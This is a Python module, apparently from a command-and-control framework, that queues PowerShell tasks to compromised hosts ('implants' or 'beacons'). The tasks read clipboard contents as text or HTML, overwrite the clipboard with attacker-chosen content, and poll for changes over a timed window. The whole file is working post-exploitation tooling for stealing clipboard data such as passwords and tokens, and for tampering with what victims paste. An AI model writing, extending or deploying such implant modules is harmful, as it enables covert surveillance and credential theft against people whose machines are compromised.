"""
Clipboard Monitor — Monitor and extract clipboard contents
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class ClipboardMonitor:
    """
    Clipboard monitoring module
    
    Methods:
    - Get clipboard contents
    - Monitor clipboard changes
    - Save clipboard history
    """
    
    @staticmethod
    def get_clipboard(implant_id: str) -> Optional[int]:
        """
        Get current clipboard contents
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            'powershell -command "Get-Clipboard"'
        )
    
    @staticmethod
    def get_clipboard_html(implant_id: str) -> Optional[int]:
        """
        Get clipboard contents as HTML
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            'powershell -command "Get-Clipboard -Format HTML"'
        )
    
    @staticmethod
    def set_clipboard(implant_id: str, content: str) -> Optional[int]:
        """
        Set clipboard contents
        
        Args:
            implant_id: Beacon ID
            content: Content to set
            
        Returns:
            Task ID or None
        """
        escaped = content.replace('"', '\\"')
        return manager.add_task(
            implant_id,
            f'powershell -command "Set-Clipboard -Value \\"{escaped}\\""'
        )
    
    @staticmethod
    def monitor_clipboard(implant_id: str, interval: int = 5, duration: int = 30) -> Optional[int]:
        """
        Monitor clipboard changes over time
        
        Args:
            implant_id: Beacon ID
            interval: Check interval in seconds
            duration: Duration in seconds
            
        Returns:
            Task ID or None
        """
        script = f"""
        $duration = {duration}
        $interval = {interval}
        $start = Get-Date
        $last = ""
        while ((Get-Date) - $start).TotalSeconds -lt $duration {{
            $content = Get-Clipboard
            if ($content -and $content -ne $last) {{
                Write-Output "[$(Get-Date -Format 'HH:mm:ss')] $content"
                $last = $content
            }}
            Start-Sleep -Seconds $interval
        }}
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "{script}"'
        )
